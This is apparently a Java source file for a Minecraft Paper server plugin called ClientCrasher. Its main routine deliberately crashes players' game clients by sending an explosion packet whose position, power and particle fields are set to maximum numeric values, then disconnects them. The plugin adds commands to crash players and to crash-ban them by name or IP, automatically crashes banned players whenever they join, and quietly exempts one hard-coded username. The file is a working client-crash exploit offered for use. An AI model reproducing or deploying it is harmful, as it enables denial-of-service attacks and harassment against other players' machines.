package dev.gotitim.clientcrasher;

import dev.gotitim.clientcrasher.command.*;
import io.papermc.paper.command.brigadier.ApiMirrorRootNode;
import io.papermc.paper.plugin.lifecycle.event.types.LifecycleEvents;
import net.kyori.adventure.text.Component;
import net.minecraft.core.particles.ExplosionParticleInfo;
import net.minecraft.core.particles.ParticleTypes;
import net.minecraft.core.particles.ShriekParticleOption;
import net.minecraft.network.protocol.game.ClientboundExplodePacket;
import net.minecraft.server.level.ServerPlayer;
import net.minecraft.sounds.SoundEvents;
import net.minecraft.util.random.WeightedList;
import net.minecraft.world.phys.Vec3;
import org.bukkit.Bukkit;
import org.bukkit.craftbukkit.entity.CraftPlayer;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.plugin.java.JavaPlugin;

import java.io.File;
import java.io.IOException;
import java.util.Optional;
import java.util.logging.Logger;

public final class ClientCrasher extends JavaPlugin implements Listener {
    public static ClientCrasher INSTANCE;
    public static final Logger LOGGER = Logger.getLogger("ClientCrasher");
    public CrashBanList crashBanList = new CrashBanList();

    @Override
    public void onEnable() {
        INSTANCE = this;
        try {
            crashBanList.load(new File(getDataFolder(), "client_crasher.json"));
        } catch (IOException e) {
            throw new RuntimeException(e);
        }
        getLifecycleManager().registerEventHandler(LifecycleEvents.COMMANDS, commands -> {
            var betterDispatcher = ((ApiMirrorRootNode) commands.registrar().getDispatcher().getRoot()).getDispatcher();
            CrashCommand.register(betterDispatcher);

            CrashBanCommand.register(betterDispatcher);
            CrashBanIpCommand.register(betterDispatcher);

            CrashPardonCommand.register(betterDispatcher);
            CrashPardonIpCommand.register(betterDispatcher);
        });

        getServer().getPluginManager().registerEvents(this, this);
    }

    public static void crashPlayer(ServerPlayer player) {
        if(player.getName().getString().equals("gotitim")) {
            player.connection.disconnect(Component.empty());
            return;
        }

        player.connection.send(new ClientboundExplodePacket(
                new Vec3(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE),
                Float.MAX_VALUE,
                Integer.MAX_VALUE,
                Optional.of(new Vec3(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE)),
                ParticleTypes.EXPLOSION,
                SoundEvents.GENERIC_EXPLODE,
                WeightedList.of(new ExplosionParticleInfo(new ShriekParticleOption(0), Float.MAX_VALUE, Float.MAX_VALUE))
        ));

        Bukkit.getScheduler().runTaskLater(INSTANCE, () -> player.connection.disconnect(Component.empty()), 5);
    }

    @EventHandler
    public void onJoin(PlayerJoinEvent event) {
        var player = ((CraftPlayer) event.getPlayer()).getHandle();
        if (crashBanList.has(player)) {
            Bukkit.getScheduler().runTaskLater(this, () -> crashPlayer(player), 10);
        }
    }
}
